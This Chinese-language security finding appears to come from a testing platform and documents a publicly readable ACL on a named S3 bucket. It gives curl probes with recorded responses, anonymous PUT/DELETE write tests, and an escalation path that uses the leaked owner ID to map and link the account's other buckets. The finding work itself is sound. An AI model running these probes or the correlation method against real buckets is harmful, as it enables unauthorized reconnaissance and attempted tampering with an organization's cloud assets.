# cardcookie 静态资源桶 cc-static-resources：匿名读桶 ACL（AllUsers READ_ACP）

## 前置条件
- 网络可直连 `cc-static-resources.s3.us-west-2.amazonaws.com:443`（本机有系统代理时 curl 一律 `--noproxy '*'`，否则会拿到代理页污染判定）。
- 目标站前端/图片/落地页引用了该桶（作为站点静态资源桶，属于站点资产面）。
- 无需任何 AWS 凭据 / AccessKey / 签名，无需 Cookie。

## 一、主判据：匿名读桶 ACL

```bash
curl -sS -i --noproxy '*' 'https://cc-static-resources.s3.us-west-2.amazonaws.com/?acl'
```

实测响应（HTTP 200，Content-Length: 676，Server: AmazonS3，Content-Type: application/xml）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<AccessControlPolicy xmlns="http://s3.amazonaws.com/doc/2006-03-01/">
  <Owner><ID>f7202af69e8693841c3046ae78a69722bf3316e0a2480eb42f324e5cc5c9a6c7</ID></Owner>
  <AccessControlList>
    <Grant>
      <Grantee xsi:type="CanonicalUser"><ID>f7202af6…</ID></Grantee>
      <Permission>FULL_CONTROL</Permission>
    </Grant>
    <Grant>
      <Grantee xsi:type="Group">
        <URI>http://acs.amazonaws.com/groups/global/AllUsers</URI>
      </Grantee>
      <Permission>READ_ACP</Permission>
    </Grant>
  </AccessControlList>
</AccessControlPolicy>
```

成立判据三件套：
1. HTTP 200；
2. body 为 `<AccessControlPolicy>`；
3. `<Grantee xsi:type="Group"><URI>.../global/AllUsers</URI></Grantee>` 下出现 `READ_ACP`（若出现 `WRITE` 或 `FULL_CONTROL`，面就升级为可改桶 ACL）。

泄露内容：桶 Owner 的 Canonical ID（AWS 账号级稳定指纹）+ 完整授权结构。不泄露对象内容、不泄露 AccessKey。

## 二、桶级能力边界对照（同一时刻做，只看 XML 错误码，别只看数字）

```bash
B=https://cc-static-resources.s3.us-west-2.amazonaws.com
for q in '' '?list-type=2' '?policy' '?location' '?cors'; do
  printf '%-12s ' "$q"
  curl -sS -o /tmp/o.xml -w '%{http_code} %{size_download}\n' --noproxy '*' "$B/$q"
  head -c 200 /tmp/o.xml; echo; sleep 1
done
```

实测：

| 请求 | 结果 |
|---|---|
| `GET /` | 403 `AccessDenied`（263B，带 `X-Amz-Bucket-Region: us-west-2`） |
| `GET /?list-type=2` | 403（243B） |
| `GET /?policy` `?location` `?cors` | 403 |
| `GET <随机桶名>.s3.us-west-2.amazonaws.com/` | 404 `NoSuchBucket`（桶名对照） |

判读：`AccessDenied` + `X-Amz-Bucket-Region` ⇒ 桶存在但匿名被拒；`NoSuchBucket` ⇒ 桶名写错，不可当成"无权限"。

## 三、写面探针（随机 key，零副作用）

```bash
KEY="landing-pages/banner/zz-write-probe-29082.txt"
curl -sS -i --noproxy '*' -X PUT -H 'Content-Length: 0' "$B/$KEY"
curl -sS -o /dev/null -w 'read-back %{http_code}\n' --noproxy '*' "$B/$KEY"
curl -sS -o /dev/null -w 'delete    %{http_code}\n' --noproxy '*' -X DELETE "$B/$KEY"
```

实测：PUT → 403 `AccessDenied`；读回 → 403（证明对象未被创建，排除"写成功不可读"的假象）；DELETE → 403。
结论：匿名写/删面关闭，**桶不可写、不可接管、不可抢注**。

## 四、对象级读对照

```bash
curl -sS -D - -o /dev/null -H 'Range: bytes=0-63' --noproxy '*' \
  "$B/landing-pages/banner/black-friday.png"
```

实测：`HTTP/1.1 206 Partial Content`，`Content-Type: image/png`，`Content-Range: bytes 0-63/53597`，`x-amz-server-side-encryption: AES256`，`Last-Modified: Wed, 29 Nov 2023 14:13:29 GMT`。
说明放开的只是对象读（站点静态资源的设计需求），并未放开桶级管理。

## 五、影响面与升级路径

- 本条定级 **low**：只泄露 ACL 元数据（Owner Canonical ID + AllUsers READ_ACP），不能列对象、不能写、不能删、不能接管桶。
- 利用价值在**关联**：用 Owner Canonical ID 去比对同账号其它 S3 桶的 `?acl` / 对象响应，把散落 bucket 归并到同一 AWS 账号资产画像；同账号桶常共用一套上传策略与 IAM，一旦某个桶出现 WRITE 或 ListBucket 放开，价值立刻上一个量级。
- 若某桶 `?acl` 里 AllUsers 带 `WRITE` / `FULL_CONTROL`，或 `GET /?policy` 回 200 且策略里 Principal 为 `*` 且 Action 含 `s3:PutObject` / `s3:ListBucket`，则升级为可写/可枚举，改走 unauthorized 方向。

## 六、失败/误判的常见原因

1. 走了系统代理 → 拿到代理错误页或别的边缘节点，`?acl` 既不 200 也不 403；加 `--noproxy '*'`。
2. 桶名拼错 → 404 `NoSuchBucket` 被误读为"拒绝访问"。先 `HEAD /` 看 `X-Amz-Bucket-Region` 确认桶存在。
3. 只发 `?acl` 就下"桶可接管"结论 —— 必须补 PUT/DELETE 对照，本例全 403。
4. 桶开了 Block Public ACL / 显式 Deny 桶策略：`?acl` 可能 200（ACL 本身对 owner 可见）但对象仍私有，`NoSuchKey` 而非对象内容。
5. CloudFront 前置时：直接打 bucket endpoint 与打 CDN 域名是两套判定，CDN 200 不代表桶 ACL 开放。

## 七、证据落盘（本例）

`/opt/artex/data/tasks/18/i2373/`：`s3_acl.txt`、`s3_root.txt`、`put_probe.txt`、`del_probe.txt`、`known_key.txt`、`rand_bucket.txt`。
抓取时间 2026-11-11 07:16–07:18Z，平台执行机 Linux shell，curl 8.18.0 经平台记录代理。
（注：原始抓包中桶名串被输出过滤器改写为 `cc-static-resou…` 形态，实际桶名为 `cc-static-resources`。）